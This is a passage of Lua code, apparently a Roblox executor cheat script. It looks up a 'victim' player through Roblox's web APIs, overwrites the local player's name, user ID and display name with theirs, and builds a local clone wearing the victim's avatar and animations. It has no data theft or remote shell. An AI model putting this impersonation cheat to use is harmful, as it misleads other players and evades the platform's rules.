                    for _, pack in pairs(AnimationPacks) do
                        setAnimation(pack)
                        currentAnimId = pack
                        break
                    end
                end
            else
                resetToDefault()
            end
        end
    })
end)

    yl:Divider({ Title = "" })

local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local HttpService = game:GetService("HttpService")
    local RunService = game:GetService("RunService")
    local Workspace = game:GetService("Workspace")
    local LocalPlayer = Players.LocalPlayer

    local _origName = LocalPlayer.Name
    local _origDisplayName = LocalPlayer.DisplayName
    local _origUserId = LocalPlayer.UserId
    local _spoofTarget = nil 

    local function resolveUserId(victim)
        local v = tostring(victim)
        if v:match("^%d+$") then return tonumber(v) end

        local ok, res = pcall(function()
            local body = HttpService:JSONEncode({
                usernames = { v },
                excludeBannedUsers = false
            })
            local raw = game:HttpPost(
                "https://users.roblox.com/v1/usernames/users",
                body,
                "application/json",
                true
            )
            return HttpService:JSONDecode(raw)
        end)

        if ok and res and res.data and res.data[1] then
            return res.data[1].id
        end

        local ok2, raw2 = pcall(function()
            return game:HttpGet(
                "https://api.roblox.com/users/get-by-username?username=" .. v,
                true
            )
        end)

        if ok2 and raw2 then
            local okJ, data = pcall(function()
                return HttpService:JSONDecode(raw2)
            end)
            if okJ and data and data.Id then
                return data.Id
            end
        end

        return nil
    end

    local function getUserInfo(userId)
        local ok, raw = pcall(function()
            return game:HttpGet(
                "https://users.roblox.com/v1/users/" .. tostring(userId),
                true
            )
        end)
        if not ok then return nil end

        local okJ, data = pcall(function()
            return HttpService:JSONDecode(raw)
        end)

        if okJ and data then return data end
        return nil
    end

    local function applyIdentityToSelf(userInfo)
        if not userInfo then return end

        LocalPlayer.Name = userInfo.name
        LocalPlayer.UserId = userInfo.id
        LocalPlayer.CharacterAppearanceId = userInfo.id
        LocalPlayer.DisplayName = userInfo.displayName

        local char = LocalPlayer.Character
        if char then
            char.Name = userInfo.name
            local hum = char:FindFirstChildOfClass("Humanoid")
            if hum then
                hum.DisplayName = userInfo.displayName
            end
        end
    end

    local function restoreIdentity()
        LocalPlayer.Name = _origName
        LocalPlayer.UserId = _origUserId
        LocalPlayer.CharacterAppearanceId = _origUserId
        LocalPlayer.DisplayName = _origDisplayName

        local char = LocalPlayer.Character
        if char then
            char.Name = _origName
            local hum = char:FindFirstChildOfClass("Humanoid")
            if hum then
                hum.DisplayName = _origDisplayName
            end
        end
    end

    local originalAnimIds = nil
    local animSnapshotTaken = false

    local function snapshotLocalAnimate()
        local char = LocalPlayer.Character
        if not char then return nil end
        local animate = char:FindFirstChild("Animate")
        if not animate then return nil end
        local function getId(pName, cName)
            local p = animate:FindFirstChild(pName)
            local c = p and p:FindFirstChild(cName)
            if not c then return nil end
            local id = tostring(c.AnimationId)
            if id == "" then return nil end
            return id:match("(%d+)")
        end
        return {
            idle1 = getId("idle", "Animation1"),
            idle2 = getId("idle", "Animation2"),
            walk  = getId("walk", "WalkAnim"),
            run   = getId("run", "RunAnim"),
            jump  = getId("jump", "JumpAnim"),
            climb = getId("climb", "ClimbAnim"),
            fall  = getId("fall", "FallAnim")
        }
    end

    local function restoreLocalAnimate(snapshot)
        local char = LocalPlayer.Character
        if not char or not snapshot then return end
        local animate = char:FindFirstChild("Animate")
        if not animate then return end
        local function setId(parent, child, id)
            local p = animate:FindFirstChild(parent)
            local c = p and p:FindFirstChild(child)
            if c and id then
                c.AnimationId = "rbxassetid://" .. tostring(id)
            end
        end
        setId("idle", "Animation1", snapshot.idle1)
        setId("idle", "Animation2", snapshot.idle2)
        setId("walk", "WalkAnim", snapshot.walk)
        setId("run", "RunAnim", snapshot.run)
        setId("jump", "JumpAnim", snapshot.jump)
        setId("climb", "ClimbAnim", snapshot.climb)
        setId("fall", "FallAnim", snapshot.fall)
    end

    local parseAssetId = function(val)
        if not val then return nil end
        if type(val) == "number" then return val > 0 and val or nil end
        local d = string.match(tostring(val), "%d+")
        return d and tonumber(d) or nil
    end

    local rgbForSave = function(c)
        if not c then return {r = 255, g = 255, b = 255} end
        return {r = math.floor(c.R * 255 + 0.5), g = math.floor(c.G * 255 + 0.5), b = math.floor(c.B * 255 + 0.5)}
    end

    local vectorForSave = function(v, fb)
        fb = fb or Vector3.zero
        if typeof(v) == "Vector3" then return {X = v.X, Y = v.Y, Z = v.Z} end
        if type(v) == "table" then
            return {X = tonumber(v.X or v.x) or fb.X, Y = tonumber(v.Y or v.y) or fb.Y, Z = tonumber(v.Z or v.z) or fb.Z}
        end
        return {X = fb.X, Y = fb.Y, Z = fb.Z}
    end

    local ACCESSORY_PROPS = {
        "HatAccessory", "HairAccessory", "FaceAccessory", "NeckAccessory", "ShouldersAccessory",
        "FrontAccessory", "BackAccessory", "WaistAccessory", "JacketAccessory", "ShortsAccessory",
        "SweaterAccessory", "TShirtAccessory", "PantsAccessory", "ShoesAccessory", "DressSkirtAccessory",
        "EyelashAccessory", "EyebrowAccessory", "MoodAccessory"
    }

    local getHeadShape = function(desc)
        local shape = ""
        pcall(function()
            for _, c in ipairs(desc:GetChildren()) do
                if c:IsA("BodyPartDescription") and c.BodyPart == Enum.BodyPart.Head then
                    local v = tostring(c.HeadShape or "")
                    if v ~= "" then shape = v break end
                end
            end
        end)
        return shape
    end

    local getMakeups = function(desc)
        local result, seen = {}, {}
        local function add(m)
            if not m then return end
            local aid = tonumber(m.AssetId)
            if not aid or aid <= 0 then return end
            local tn = m.MakeupType and m.MakeupType.Name or tostring(m.MakeupType or "")
            local o = tonumber(m.Order) or 1
            local k = tostring(aid) .. "|" .. tn .. "|" .. tostring(o)
            if seen[k] then return end
            seen[k] = true
            result[#result + 1] = {Order = o, AssetId = aid, MakeupType = tn}
        end
        pcall(function()
            for _, c in ipairs(desc:GetChildren()) do
                if c:IsA("MakeupDescription") then add(c) end
            end
        end)
        pcall(function()
            if #result == 0 and type(desc.GetMakeups) == "function" then
                for _, m in ipairs(desc:GetMakeups()) do add(m) end
            end
        end)
        return result
    end

    local getLayeredAccessories = function(desc)
        local result = {}
        pcall(function()
            if type(desc.GetAccessories) ~= "function" then return end
            for _, a in ipairs(desc:GetAccessories(true)) do
                if a.IsLayered then
                    result[#result + 1] = {
                        Rotation = vectorForSave(a.Rotation), AssetId = a.AssetId,
                        AccessoryType = a.AccessoryType and a.AccessoryType.Name or "Unknown",
                        Position = vectorForSave(a.Position), Order = a.Order or 1,
                        IsLayered = true, Puffiness = a.Puffiness or 0.5,
                        Scale = vectorForSave(a.Scale, Vector3.one)
                    }
                end
            end
        end)
        return result
    end

    local getRefinements = function(desc)
        local refs = {}
        pcall(function()
            if type(desc.GetAccessories) ~= "function" then return end
            for _, a in ipairs(desc:GetAccessories(true)) do
                local id = tostring(a.AssetId or 0)
                if id ~= "0" then
                    local p, s, r = a.Position, a.Scale, a.Rotation
                    local hp = p and p.Magnitude > 0.0001
                    local hs = s and (math.abs(s.X - 1) > 0.0001 or math.abs(s.Y - 1) > 0.0001 or math.abs(s.Z - 1) > 0.0001)
                    local hr = r and r.Magnitude > 0.0001
                    if hp or hs or hr then
                        local ref = refs[id] or {}
                        if hp then ref.Position = vectorForSave(p) end
                        if hs then ref.Scale = vectorForSave(s, Vector3.one) end
                        if hr then ref.Rotation = vectorForSave(r) end
                        refs[id] = ref
                    end
                end
            end
        end)
        return refs
    end

    local createCopiedProperties = function(desc)
        if not desc then return nil end
        local accLists = {}
        for _, cat in ipairs(ACCESSORY_PROPS) do accLists[cat] = {} end

        local function add(cat, id)
            if not accLists[cat] then return end
            id = tostring(id or "")
            if id ~= "" and id ~= "0" and not table.find(accLists[cat], id) then
                table.insert(accLists[cat], id)
            end
        end

        for _, cat in ipairs(ACCESSORY_PROPS) do
            pcall(function()
                for id in tostring(desc[cat] or ""):gmatch("%d+") do add(cat, id) end
            end)
        end

        pcall(function()
            if type(desc.GetAccessories) == "function" then
                local map = {
                    [Enum.AccessoryType.Hat] = "HatAccessory", [Enum.AccessoryType.Hair] = "HairAccessory",
                    [Enum.AccessoryType.Face] = "FaceAccessory", [Enum.AccessoryType.Neck] = "NeckAccessory",
                    [Enum.AccessoryType.Shoulder] = "ShouldersAccessory", [Enum.AccessoryType.Front] = "FrontAccessory",
                    [Enum.AccessoryType.Back] = "BackAccessory", [Enum.AccessoryType.Waist] = "WaistAccessory",
                    [Enum.AccessoryType.TShirt] = "TShirtAccessory", [Enum.AccessoryType.Shirt] = "ShirtAccessory",
                    [Enum.AccessoryType.Pants] = "PantsAccessory", [Enum.AccessoryType.Jacket] = "JacketAccessory",
                    [Enum.AccessoryType.Sweater] = "SweaterAccessory", [Enum.AccessoryType.Shorts] = "ShortsAccessory",
                    [Enum.AccessoryType.LeftShoe] = "ShoesAccessory", [Enum.AccessoryType.RightShoe] = "ShoesAccessory",
                    [Enum.AccessoryType.DressSkirt] = "DressSkirtAccessory", [Enum.AccessoryType.Eyebrow] = "EyebrowAccessory",
                    [Enum.AccessoryType.Eyelash] = "EyelashAccessory"
                }
                for _, a in ipairs(desc:GetAccessories(true)) do
                    if not a.IsLayered then
                        local cat = map[a.AccessoryType]
                        if cat then add(cat, a.AssetId) end
                    end
                end
            end
        end)

        local props = {
            WalkAnimation = desc.WalkAnimation or 0, MoodAnimation = desc.MoodAnimation or 0,
            ClimbAnimation = desc.ClimbAnimation or 0, FallAnimation = desc.FallAnimation or 0,
            RunAnimation = desc.RunAnimation or 0, SwimAnimation = desc.SwimAnimation or 0,
            IdleAnimation = desc.IdleAnimation or 0, JumpAnimation = desc.JumpAnimation or 0,
            Face = desc.Face or 0, Shirt = desc.Shirt or 0, Pants = desc.Pants or 0, GraphicTShirt = desc.GraphicTShirt or 0,
            RightArmColor = rgbForSave(desc.RightArmColor), TorsoColor = rgbForSave(desc.TorsoColor),
            RightLegColor = rgbForSave(desc.RightLegColor), LeftLegColor = rgbForSave(desc.LeftLegColor),
            LeftArmColor = rgbForSave(desc.LeftArmColor), HeadColor = rgbForSave(desc.HeadColor),
            Head = desc.Head or 0, Torso = desc.Torso or 0, LeftArm = desc.LeftArm or 0, RightArm = desc.RightArm or 0,
            LeftLeg = desc.LeftLeg or 0, RightLeg = desc.RightLeg or 0, HeadShape = getHeadShape(desc),
            MakeupItems = getMakeups(desc), ProportionScale = desc.ProportionScale or 0, DepthScale = desc.DepthScale or 1,
            HeightScale = desc.HeightScale or 1, WidthScale = desc.WidthScale or 1, BodyTypeScale = desc.BodyTypeScale or 0,
            HeadScale = desc.HeadScale or 1, LayeredAccessories = getLayeredAccessories(desc),
            AccessoryRefinements = getRefinements(desc), StaticFacialAnimation = false
        }

        for _, cat in ipairs(ACCESSORY_PROPS) do
            props[cat] = table.concat(accLists[cat], ",")
        end

        pcall(function() props.StaticFacialAnimation = desc.StaticFacialAnimation == true end)

        pcall(function()
            local all = {}
            for _, a in ipairs(desc:GetAccessories(true)) do
                local e = {AssetId = a.AssetId, AccessoryType = a.AccessoryType and a.AccessoryType.Name or "Unknown", IsLayered = a.IsLayered == true}
                if a.Order ~= nil then e.Order = a.Order end
                if a.Puffiness ~= nil then e.Puffiness = a.Puffiness end
                all[#all + 1] = e
            end
            props.AllAccessories = all
        end)

        pcall(function() if type(desc.GetEmotes) == "function" then props.Emotes = desc:GetEmotes() end end)
        pcall(function() if type(desc.GetEquippedEmotes) == "function" then props.EquippedEmotes = desc:GetEquippedEmotes() end end)

        return props
    end

    local applyHeadShapeToDesc = function(desc, props)
        if not desc or type(props) ~= "table" then return false end
        local shape = tostring(props.HeadShape or ""):match("^%s*(.-)%s*$")
        if shape == "" then return false end
        local headId = parseAssetId(props.Head) or parseAssetId(props.HeadAssetId)
        if not headId then return false end
        return pcall(function()
            local hd = Instance.new("BodyPartDescription")
            hd.BodyPart = Enum.BodyPart.Head
            hd.AssetId = headId
            hd.HeadShape = shape
            hd.Parent = desc
        end)
    end

    local reconstructHumanoidDescription = function(props)
        local desc = Instance.new("HumanoidDescription")
        if type(props) ~= "table" then return desc end
        local hs = tostring(props.HeadShape or ""):match("^%s*(.-)%s*$")
        local hasHS = hs ~= ""
        local hsApplied = applyHeadShapeToDesc(desc, props)

        for _, prop in ipairs({
            "Face", "Shirt", "Pants", "GraphicTShirt", "Head", "Torso",
            "LeftArm", "RightArm", "LeftLeg", "RightLeg",
            "WalkAnimation", "MoodAnimation", "ClimbAnimation", "FallAnimation",
            "RunAnimation", "SwimAnimation", "IdleAnimation", "JumpAnimation"
        }) do
            local id = parseAssetId(props[prop])
            if id and not (prop == "Head" and hasHS and hsApplied) then
                pcall(function() desc[prop] = id end)
            end
        end

        if props.StaticFacialAnimation ~= nil then
            pcall(function() desc.StaticFacialAnimation = props.StaticFacialAnimation == true end)
        end
        if type(props.Emotes) == "table" then pcall(function() desc:SetEmotes(props.Emotes) end) end
        if type(props.EquippedEmotes) == "table" then pcall(function() desc:SetEquippedEmotes(props.EquippedEmotes) end) end

        if type(props.MakeupItems) == "table" then
            for _, m in ipairs(props.MakeupItems) do
                pcall(function()
                    local aid = parseAssetId(m.AssetId)
                    local mt = Enum.MakeupType[tostring(m.MakeupType)]
                    if aid and mt then
                        local md = Instance.new("MakeupDescription")
                        md.AssetId = aid
                        md.Order = tonumber(m.Order) or 1
                        md.MakeupType = mt
                        md.Parent = desc
                    end
                end)
            end
        end

        local refs = props.AccessoryRefinements or {}
        if props.AllAccessories and type(props.AllAccessories) == "table" then
            local accs = {}
            for _, e in ipairs(props.AllAccessories) do
                if type(e) == "table" and e.AssetId and e.AccessoryType then
                    local aid = parseAssetId(e.AssetId)
                    local at = Enum.AccessoryType[e.AccessoryType]
                    if aid and at then
                        local a = {AssetId = aid, AccessoryType = at}
                        local ref = refs[tostring(aid)] or e
                        if ref then
                            if ref.Position then a.Position = vectorForSave(ref.Position, Vector3.zero) end
                            if ref.Rotation then a.Rotation = vectorForSave(ref.Rotation, Vector3.zero) end
                            if ref.Scale then a.Scale = vectorForSave(ref.Scale, Vector3.one) end
                        end
                        if e.IsLayered then
                            a.IsLayered = true
                            a.Order = tonumber(e.Order) or 0
                            if e.Puffiness ~= nil then a.Puffiness = tonumber(e.Puffiness) or 0 end
                        end
                        table.insert(accs, a)
                    end
                end
            end
            pcall(function() desc:SetAccessories(accs, true) end)
        else
            for _, pn in ipairs(ACCESSORY_PROPS) do
                if props[pn] ~= nil then pcall(function() desc[pn] = tostring(props[pn]) end) end
            end
        end

        for _, cn in ipairs({"RightArmColor", "TorsoColor", "RightLegColor", "LeftLegColor", "LeftArmColor", "HeadColor"}) do
            local cd = props[cn]
            if type(cd) == "table" then
                pcall(function()
                    desc[cn] = Color3.fromRGB(cd.r or cd.R or 255, cd.g or cd.G or 255, cd.b or cd.B or 255)
                end)
            end
        end

        for _, sn in ipairs({"ProportionScale", "DepthScale", "HeightScale", "WidthScale", "BodyTypeScale", "HeadScale"}) do
            if props[sn] ~= nil then pcall(function() desc[sn] = tonumber(props[sn]) or 1 end) end
        end

        return desc
    end

    local getEnumRig = function(v)
        if typeof(v) == "EnumItem" then return v end
        if tostring(v or ""):find("R6") then return Enum.HumanoidRigType.R6 end
        return Enum.HumanoidRigType.R15
    end

    local getFeetY = function(model)
        local names = {"LeftFoot", "RightFoot", "Left Leg", "Right Leg"}
        local low, found, seen = math.huge, false, {}
        for _, n in ipairs(names) do
            local f = model:FindFirstChild(n, true)
            if f and f:IsA("BasePart") and not seen[f] then
                seen[f] = true; found = true
                local h = f.Size / 2
                for _, x in ipairs({-h.X, h.X}) do
                    for _, y in ipairs({-h.Y, h.Y}) do
                        for _, z in ipairs({-h.Z, h.Z}) do
                            low = math.min(low, f.CFrame:PointToWorldSpace(Vector3.new(x, y, z)).Y)
                        end
                    end
                end
            end
        end
        return found and low or nil
    end

    local function getPlayerAnimIdsFromChar(player)
        if not player or not player.Character then return nil end
        local animate = player.Character:FindFirstChild("Animate")
        if not animate then return nil end
        local function getId(pName, cName)
            local p = animate:FindFirstChild(pName)
            local c = p and p:FindFirstChild(cName)
            if not c then return nil end
            local id = tostring(c.AnimationId)
            if id == "" then return nil end
            return id:match("(%d+)")
        end
        return {
            idle1 = getId("idle", "Animation1"),
            idle2 = getId("idle", "Animation2"),
            walk  = getId("walk", "WalkAnim"),
            run   = getId("run", "RunAnim"),
            jump  = getId("jump", "JumpAnim"),
            climb = getId("climb", "ClimbAnim"),
            fall  = getId("fall", "FallAnim")
        }
    end

    local S = {
        model = nil, rootPart = nil, building = false, buildId = 0,
        hiddenParts = {}, hiddenDecals = {}, collisionParts = {}, connections = {},
        groundOffset = Vector3.zero, groundOffsetValid = false, neutralCloneFeetRootOffsetY = nil,
        swimOffset = Vector3.zero, currentVerticalOffset = Vector3.zero,
        lastSwimming = false, swimTransitionActive = false, swimTransitionStart = Vector3.zero,
        swimTransitionStartedAt = 0, missingRecoveryPending = false, hiddenInFirstPerson = false,
        animator = nil, tracks = {}, activeState = nil
    }

    local function setConn(name, sig, cb)
        if S.connections[name] then pcall(function() S.connections[name]:Disconnect() end) end
        if sig and cb then S.connections[name] = sig:Connect(cb) else S.connections[name] = nil end
    end

    local function clearConns()
        for k, c in pairs(S.connections) do
            pcall(function() c:Disconnect() end)
            S.connections[k] = nil
        end
        table.clear(S.collisionParts)
    end

    local function hideInst(inst)
        if not inst then return end
        local char = LocalPlayer.Character
        if not char or not inst:IsDescendantOf(char) then return end
        if inst:FindFirstAncestorOfClass("Tool") or inst:FindFirstAncestorOfClass("VehicleSeat") then return end
        local top = inst
        while top and top.Parent and top.Parent ~= char do top = top.Parent end
        if not top or top.Parent ~= char then return end

        if top:IsA("Accessory") then
        elseif top:IsA("BasePart") then
            local bodyNames = {
                Head = true, HumanoidRootPart = true, Torso = true,
                UpperTorso = true, LowerTorso = true,
                ["Left Arm"] = true, ["Right Arm"] = true,
                ["Left Leg"] = true, ["Right Leg"] = true,
                LeftUpperArm = true, LeftLowerArm = true, LeftHand = true,
                RightUpperArm = true, RightLowerArm = true, RightHand = true,
                LeftUpperLeg = true, LeftLowerLeg = true, LeftFoot = true,
                RightUpperLeg = true, RightLowerLeg = true, RightFoot = true
            }
            if not bodyNames[top.Name] then return end
            if inst:IsA("BasePart") and inst ~= top and inst.Parent == top and not bodyNames[inst.Name] then return end
        else return end

        if inst:IsA("BasePart") then
            if S.hiddenParts[inst] == nil then S.hiddenParts[inst] = inst.LocalTransparencyModifier end
            inst.LocalTransparencyModifier = 1
        elseif inst:IsA("Decal") or inst:IsA("Texture") then
            if S.hiddenDecals[inst] == nil then S.hiddenDecals[inst] = inst.Transparency end
            inst.Transparency = 1
        end
    end

    local function hideChar(char)
        if not char then return end
        for _, i in ipairs(char:GetDescendants()) do hideInst(i) end
        setConn("vis", char.DescendantAdded, hideInst)
    end

    local function restoreChar()
        for p, o in pairs(S.hiddenParts) do
            pcall(function() if p and p.Parent then p.LocalTransparencyModifier = o end end)
        end
        table.clear(S.hiddenParts)
        for d, o in pairs(S.hiddenDecals) do
            pcall(function() if d and d.Parent then d.Transparency = o end end)
        end
        table.clear(S.hiddenDecals)
    end

    local function enforceHidden()
        for p in pairs(S.hiddenParts) do
            if p and p.Parent and p.LocalTransparencyModifier ~= 1 then p.LocalTransparencyModifier = 1 end
        end
        for d in pairs(S.hiddenDecals) do
            if d and d.Parent and d.Transparency ~= 1 then d.Transparency = 1 end
        end
    end

    local function disableCol(inst)
        if not inst or not inst:IsA("BasePart") then return end
        S.collisionParts[inst] = true
        pcall(function()
            if inst.CanCollide then inst.CanCollide = false end
            if inst.CanTouch then inst.CanTouch = false end
            if inst.CanQuery then inst.CanQuery = false end
            if not inst.Massless then inst.Massless = true end
        end)
    end

    local function enforceNoCol()
        for i in pairs(S.collisionParts) do
            if i and i.Parent then
                pcall(function()
                    if i.CanCollide then i.CanCollide = false end
                    if i.CanTouch then i.CanTouch = false end
                    if i.CanQuery then i.CanQuery = false end
                    if not i.Massless then i.Massless = true end
                end)
            else S.collisionParts[i] = nil end
        end
    end

    local function validModel(m)
        if not m or not m:IsA("Model") then return false end
        if not m:IsDescendantOf(Workspace) then return false end
        if not m:FindFirstChildOfClass("Humanoid") then return false end
        local r = m:FindFirstChild("HumanoidRootPart", true) or m.PrimaryPart or m:FindFirstChild("Head", true)
        return r ~= nil and r:IsA("BasePart")
    end

    local function prepModel(m)
        local h = m:FindFirstChildOfClass("Humanoid")
        if h then
            h.DisplayDistanceType = Enum.HumanoidDisplayDistanceType.None
            h.RequiresNeck = false
            h.AutomaticScalingEnabled = false
            pcall(function()
                h:ChangeState(Enum.HumanoidStateType.Running)
                h:SetStateEnabled(Enum.HumanoidStateType.Running, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Jumping, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Freefall, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Landed, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Swimming, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Climbing, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
            end)
        end

        local root = m:FindFirstChild("HumanoidRootPart") or m.PrimaryPart
        for _, i in ipairs(m:GetDescendants()) do
            if i:IsA("BasePart") then
                i.Anchored = (i == root)
                i.CanCollide = false; i.CanTouch = false; i.CanQuery = false; i.Massless = true
                i.LocalTransparencyModifier = 0
            elseif i:IsA("Decal") or i:IsA("Texture") then
                pcall(function() i.LocalTransparencyModifier = 0 end)
            elseif i:IsA("Script") or i:IsA("LocalScript") then
                pcall(function() i.Disabled = true end)
            end
        end
    end

    local function setStagingVis(m, hidden)
        if not m then return end
        for _, i in ipairs(m:GetDescendants()) do
            if i:IsA("BasePart") then i.LocalTransparencyModifier = hidden and 1 or 0
            elseif i:IsA("Decal") or i:IsA("Texture") then pcall(function() i.LocalTransparencyModifier = hidden and 1 or 0 end) end
        end
    end

    local function isFirstPerson(char)
        local cam = Workspace.CurrentCamera
        local head = char and char:FindFirstChild("Head", true)
        local h = char and char:FindFirstChildOfClass("Humanoid")
        if not cam or not head or not h then return false end
        local d = (cam.CFrame.Position - head.Position).Magnitude
        local f = cam.CameraSubject == h or (cam.CameraSubject and cam.CameraSubject:IsDescendantOf(char))
        return f and d <= 1.65
    end

    local function setFirstPersonVis(hidden)
        if not S.model or S.hiddenInFirstPerson == hidden then return end
        S.hiddenInFirstPerson = hidden
        for _, i in ipairs(S.model:GetDescendants()) do
            if i:IsA("BasePart") then i.LocalTransparencyModifier = hidden and 1 or 0
            elseif i:IsA("Decal") or i:IsA("Texture") then pcall(function() i.LocalTransparencyModifier = hidden and 1 or 0 end) end
        end
    end

    local function destroyOrphans(except)
        for _, i in ipairs(Workspace:GetDescendants()) do
            if i:IsA("Model") and i.Name == "LocalWearer_LocalTryOn" and i ~= except then
                pcall(function() i:Destroy() end)
            end
        end
    end

    local function calcSwimOffset(char, m, cr, gr)
        local ct = char:FindFirstChild("UpperTorso") or char:FindFirstChild("Torso") or cr
        local mt = m:FindFirstChild("UpperTorso") or m:FindFirstChild("Torso") or gr
        return Vector3.new(0, cr.CFrame:ToObjectSpace(ct.CFrame).Y - gr.CFrame:ToObjectSpace(mt.CFrame).Y, 0)
    end

    local function calcGround(char, m, cur)
        if not char or not m then return nil end
        local cf, mf = getFeetY(char), getFeetY(m)
        if not cf or not mf then return nil end
        return Vector3.new(0, cf - mf + (cur and cur.Y or 0), 0)
    end

    local function updateAnimation(char, model)
        if not S.animator or not S.rootPart or not S.model then return end

        local charHum = char:FindFirstChildOfClass("Humanoid")
        local charRoot = char:FindFirstChild("HumanoidRootPart") or char.PrimaryPart
        if not charHum or not charRoot then return end

        local state = charHum:GetState()
        local speed = Vector3.new(charRoot.AssemblyLinearVelocity.X, 0, charRoot.AssemblyLinearVelocity.Z).Magnitude
        local vertVel = charRoot.AssemblyLinearVelocity.Y
        local moveDir = charHum.MoveDirection.Magnitude

        local targetKey = "idle1"

        if state == Enum.HumanoidStateType.Seated then
            targetKey = "idle1"
        elseif state == Enum.HumanoidStateType.Swimming then
            targetKey = (speed > 1 or vertVel ~= 0) and "walk" or "idle1"
        elseif state == Enum.HumanoidStateType.Climbing then
            targetKey = "climb"
        elseif state == Enum.HumanoidStateType.Jumping then
            targetKey = "jump"
        elseif state == Enum.HumanoidStateType.Freefall then
            targetKey = "fall"
        elseif moveDir > 0.05 and speed > 1.5 then
            targetKey = (speed > 14) and "run" or "walk"
        end

        if targetKey == "idle1" and S.tracks.idle2 and (tick() % 10 > 5) then
            targetKey = "idle2"
        end

        if S.activeState ~= targetKey then
            for k, track in pairs(S.tracks) do
                if k ~= targetKey then
                    pcall(function() track:Stop(0.15) end)
                end
            end

            local targetTrack = S.tracks[targetKey] or S.tracks["idle1"]
            if targetTrack and not targetTrack.IsPlaying then
                pcall(function()
                    targetTrack:Play(0.15, 1, 1)
                    targetTrack:AdjustWeight(1, 0.1)
                    if targetKey == "walk" or targetKey == "run" then
                        targetTrack:AdjustSpeed(math.clamp(speed / 14, 0.5, 1.5))
                    elseif targetKey == "climb" then
                        targetTrack:AdjustSpeed(vertVel > 0 and 1 or -1)
                    end
                end)
            end
            S.activeState = targetKey
        else
            local targetTrack = S.tracks[targetKey]
            if targetTrack and targetTrack.IsPlaying then
                pcall(function() targetTrack:AdjustWeight(1, 0.1) end)
                if targetKey == "walk" or targetKey == "run" then
                    pcall(function() targetTrack:AdjustSpeed(math.clamp(speed / 14, 0.5, 1.5)) end)
                elseif targetKey == "climb" then
                    pcall(function() targetTrack:AdjustSpeed(vertVel > 0 and 1 or -1) end)
                end
            end
        end
    end

    local function stopLocalTryOn(preserve)
        S.buildId = S.buildId + 1
        S.building = false
        S.missingRecoveryPending = false
        clearConns()
        if S.model then pcall(function() S.model:Destroy() end) S.model = nil end
        destroyOrphans(nil)
        S.rootPart = nil
        S.groundOffset = Vector3.zero
        S.groundOffsetValid = false
        S.neutralCloneFeetRootOffsetY = nil
        S.swimOffset = Vector3.zero
        S.currentVerticalOffset = Vector3.zero
        S.lastSwimming = false
        S.swimTransitionActive = false
        S.hiddenInFirstPerson = false
        restoreChar()

        if S.animator then
            for _, track in pairs(S.tracks) do
                pcall(function() track:Stop(0) end)
            end
        end
        S.animator = nil
        S.tracks = {}
        S.activeState = nil
    end

    local function tryOnProperties(properties, rigTypeStr, victimAnimIds)
        if not animSnapshotTaken then
            originalAnimIds = snapshotLocalAnimate()
            animSnapshotTaken = true
        end

        if S.building then return false, "构建中" end
        local char = LocalPlayer.Character
        local pH = char and char:FindFirstChildOfClass("Humanoid")
        if not char or not char.Parent or not pH then return false, "角色不可用" end
        if pH.Sit or pH.SeatPart ~= nil or pH:GetState() == Enum.HumanoidStateType.Seated then return false, "坐下时无法试穿" end

        stopLocalTryOn(true)
        S.buildId = S.buildId + 1
        local buildId = S.buildId
        S.building = true
        local rigType = getEnumRig(rigTypeStr)

        local desc = reconstructHumanoidDescription(properties)
        local okC, mOrE = pcall(function() return Players:CreateHumanoidModelFromDescriptionAsync(desc, rigType) end)
        pcall(function() desc:Destroy() end)
        if not okC or not mOrE or not mOrE:IsA("Model") then
            S.building = false
            return false, tostring(mOrE)
        end

        local model = mOrE
        local setupErr
        local okSetup = pcall(function()
            model.Name = "LocalWearer_LocalTryOn"
            prepModel(model)
            for _, i in ipairs(model:GetDescendants()) do disableCol(i) end
            setConn("col", model.DescendantAdded, disableCol)
            setConn("preSim", RunService.PreSimulation, enforceNoCol)
            enforceNoCol()

            local genRoot = model:FindFirstChild("HumanoidRootPart", true) or model.PrimaryPart or model:FindFirstChild("Head", true)
            local charRoot = char:FindFirstChild("HumanoidRootPart") or char.PrimaryPart
            if not genRoot then error("缺根") end
            if not charRoot then error("角色缺根") end

            setStagingVis(model, true)
            genRoot.CFrame = charRoot.CFrame + Vector3.new(0, 100, 0)
            model.Parent = Workspace
            if not validModel(model) then error("无效") end
            S.model = model

            RunService.Heartbeat:Wait()
            if not validModel(model) then error("未稳定") end

            genRoot = model:FindFirstChild("HumanoidRootPart", true) or model.PrimaryPart or model:FindFirstChild("Head", true)
            if not genRoot then error("根消失") end

            genRoot.CFrame = charRoot.CFrame
            local initial = pH:GetState()
            local swimming = initial == Enum.HumanoidStateType.Swimming
            S.currentVerticalOffset = Vector3.zero
            S.rootPart = genRoot
            S.swimOffset = calcSwimOffset(char, model, charRoot, genRoot)

            local cF = getFeetY(model)
            S.neutralCloneFeetRootOffsetY = cF and (cF - charRoot.Position.Y) or nil
            S.groundOffset = calcGround(char, model, Vector3.zero)
            if not S.groundOffset then error("地面对齐失败") end
            S.groundOffsetValid = true
            S.lastSwimming = swimming
            S.currentVerticalOffset = swimming and S.swimOffset or S.groundOffset
            S.rootPart.CFrame = charRoot.CFrame + S.currentVerticalOffset

            enforceNoCol()
            setStagingVis(model, false)
            S.hiddenInFirstPerson = false
            setFirstPersonVis(isFirstPerson(char))

            local hum = model:FindFirstChildOfClass("Humanoid")
            local anim = hum and hum:FindFirstChildOfClass("Animator")

            if not victimAnimIds then
                if originalAnimIds then
                    victimAnimIds = originalAnimIds
                else
                    local animate = model:FindFirstChild("Animate")
                    if animate then
                        victimAnimIds = {
                            idle1 = animate.idle and animate.idle.Animation1 and animate.idle.Animation1.AnimationId:match("%d+"),
                            idle2 = animate.idle and animate.idle.Animation2 and animate.idle.Animation2.AnimationId:match("%d+"),
                            walk  = animate.walk and animate.walk.WalkAnim and animate.walk.WalkAnim.AnimationId:match("%d+"),
                            run   = animate.run and animate.run.RunAnim and animate.run.RunAnim.AnimationId:match("%d+"),
                            jump  = animate.jump and animate.jump.JumpAnim and animate.jump.JumpAnim.AnimationId:match("%d+"),
                            climb = animate.climb and animate.climb.ClimbAnim and animate.climb.ClimbAnim.AnimationId:match("%d+"),
                            fall  = animate.fall and animate.fall.FallAnim and animate.fall.FallAnim.AnimationId:match("%d+")
                        }
                    end
                end
            end

